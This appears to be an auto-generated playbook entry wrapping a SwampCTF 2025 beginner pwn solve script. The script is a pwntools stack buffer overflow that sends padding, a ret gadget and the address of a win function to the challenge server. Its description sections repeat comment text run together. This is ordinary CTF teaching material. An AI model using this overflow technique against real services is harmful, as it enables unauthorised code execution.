# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0611DB77E00C8AD`
> Repository: ufsit/SwampCTF-2025-Challenges
> Original path: pwn/Beginner Pwn 2/solve/exploit.py
> Source: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/Beginner%20Pwn%202/solve/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** SwampCTF 2025 Challenges
**Difficulty:** 

## Description

Load the binary Start the process p = process("./binary") p = gdb.debug("./bin", "break main\nrun") Find the address of the win function Determine offset to return address (found using a cyclic pattern and gdb) Construct the payload Send the payload Interact with the shell if needed

## Concept

Load the binary Start the process p = process("./binary") p = gdb.debug("./bin", "break main\nrun") Find the address of the win function Determine offset to return address (found using a cyclic pattern and gdb) Construct the payload Send the payload Interact with the shell if needed

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

Load the binary Start the process p = process("./binary") p = gdb.debug("./bin", "break main\nrun") Find the address of the win function Determine offset to return address (found using a cyclic pattern and gdb) Construct the payload Send the payload Interact with the shell if needed

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *

# Load the binary
binary = ELF("./binary")

# Start the process
#p = process("./binary")
p = remote("chals.swampctf.com", 40001)
#p = gdb.debug("./bin", "break main\nrun")
# Find the address of the win function
win_address = binary.symbols['win']
log.info(f"win function address: {hex(win_address)}")

# Determine offset to return address (found using a cyclic pattern and gdb)
offset = 18  # Adjust this based on actual binary analysis

ret_addr = next(binary.search(asm('ret'), executable = True))
log.info(f"Ret address {hex(ret_addr)}")

# Construct the payload
payload = b"A" * offset  # Fill up to the return address
payload += p64(ret_addr)
payload += p64(win_address)  # Overwrite return address with win function

# Send the payload
p.sendline(payload)

# Interact with the shell if needed
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ufsit/SwampCTF-2025-Challenges`
- Path: `pwn/Beginner Pwn 2/solve/exploit.py`
- Commit: `c279baf433ddc9ebf417d5e086603aceba5b19b7`
- URL: https://github.com/ufsit/SwampCTF-2025-Challenges/blob/c279baf433ddc9ebf417d5e086603aceba5b19b7/pwn/Beginner%20Pwn%202/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
